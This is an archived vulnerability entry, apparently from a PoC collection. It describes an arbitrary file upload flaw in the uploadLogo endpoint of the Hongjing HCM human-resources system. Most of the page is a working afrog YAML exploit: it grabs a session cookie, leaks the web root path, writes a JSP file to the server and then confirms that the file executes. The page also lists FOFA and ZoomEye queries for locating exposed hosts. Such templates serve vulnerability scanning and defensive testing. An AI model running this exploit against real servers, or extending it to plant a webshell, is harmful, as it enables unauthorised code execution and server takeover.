---
title: 'hjsoft-uploadlogo-fileupload: 宏景人力资源信息管理系统 uploadLogo 任意文件上传'
cve: ''
severity: 高危
type: ''
vendor: 宏景
product: 宏景人力资源信息管理系统
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hjsoft-uploadlogo-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/6JeT6fmxe9N1cRDN1rOmNuK14sFMQiDH-Ey5B9kOUenY_wnkgd0hPoFRn1dtemFdvU5LIKQhHsPqWVlCmE0hO4wXHUX2tkLNIeZlHOc5ACnjiBcUHXRR3106T7M4YIAhlzmqtObcuS7M66Wb2ppKfC4e1Nk
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AF%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E4%BF%A1%E6%81%AF%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FuploadLogo%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3378527.html
- https://blog.csdn.net/assembly8low/article/details/148921583
- https://cn-sec.com/archives/3420022.html
- https://www.ddpoc.com/DVB-2025-8957.html
- https://www.cnblogs.com/pursue-security/p/17704105.html
---

# hjsoft-uploadlogo-fileupload: 宏景人力资源信息管理系统 uploadLogo 任意文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6JeT6fmxe9N1cRDN1rOmNuK14sFMQiDH-Ey5B9kOUenY_wnkgd0hPoFRn1dtemFdvU5LIKQhHsPqWVlCmE0hO4wXHUX2tkLNIeZlHOc5ACnjiBcUHXRR3106T7M4YIAhlzmqtObcuS7M66Wb2ppKfC4e1Nk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：宏景人力资源信息管理系统
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

宏景人力资源信息管理系统uploadLogo存在任意文件上传漏洞，可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。fofa: app="HJSOFT-HCM"zoomeye: app:"宏景 HCM"

## PoC

```yaml
id: hjsoft-uploadlogo-fileupload

info:
  name: 宏景人力资源信息管理系统 uploadLogo 任意文件上传
  author: zan8in
  severity: critical
  verified: true
  description: |-
    宏景人力资源信息管理系统uploadLogo存在任意文件上传漏洞，可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。
    fofa: app="HJSOFT-HCM"
    zoomeye: app:"宏景 HCM"
  reference:
    - https://mp.weixin.qq.com/s/1h-5ZwCTIg-rU4ydR7NKIQ
  tags: hjsoft,fileupload
  created: 2025/01/01

set:
  rboundary: randomLowercase(8)
  filename: randomLowercase(10)
  randbody: randomLowercase(32)
rules:
  r0:
    request:
      method: GET
      path: /module/system/qrcard/mobilewrite/qrcardmain.jsp
    expression: response.status == 200 && response.headers['set-cookie'].icontains('JSESSIONID')
    output:
      search: '"Set-Cookie: (?P<cookie>.+)".bsubmatch(response.raw_header)'
      cookie: search["cookie"]
  r1:
    request:
      method: POST
      path: /sys/cms/uploadLogo.do?b_upload=upload&isClose=2&type=1
      headers:
        Cookie: "{{cookie}}"
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="path"


        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="lfType"

        0
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="logofile"; filename=""
        Content-Type: image/gif

        <%= "{{randbody}}" %>
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="twoFile"; filename=""
        Content-Type: image/gif

        <%= "{{randbody}}" %>
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 200 && response.body.bcontains(b'document.getElementById("pathvalue").value=')
    output:
      search2: '"value=\"(?P<pathname>.+)images\";".bsubmatch(response.body)'
      pathname: search2["pathname"]
  r2:
    request:
      method: POST
      path: /sys/cms/uploadLogo.do?b_upload=upload&isClose=2&type=1
      headers:
        Cookie: "{{cookie}}"
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="path"

        {{pathname}}{{filename}}.jsp
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="lfType"

        0
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="logofile"; filename=""
        Content-Type: image/gif

        <%= "{{randbody}}" %>
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="twoFile"; filename=""
        Content-Type: image/gif

        <%= "{{randbody}}" %>
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 200
  r3:
    request:
      method: GET
      path: /{{filename}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_hjsoft-uploadlogo-fileupload-宏景人力资源信息管理系统-uploadlogo-任意文件上传.yaml`](../../pocs/2025/2025_hjsoft-uploadlogo-fileupload-宏景人力资源信息管理系统-uploadlogo-任意文件上传.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hjsoft-uploadlogo-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AF%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E4%BF%A1%E6%81%AF%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FuploadLogo%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3378527.html
- https://blog.csdn.net/assembly8low/article/details/148921583
- https://cn-sec.com/archives/3420022.html
- https://www.ddpoc.com/DVB-2025-8957.html
- https://www.cnblogs.com/pursue-security/p/17704105.html
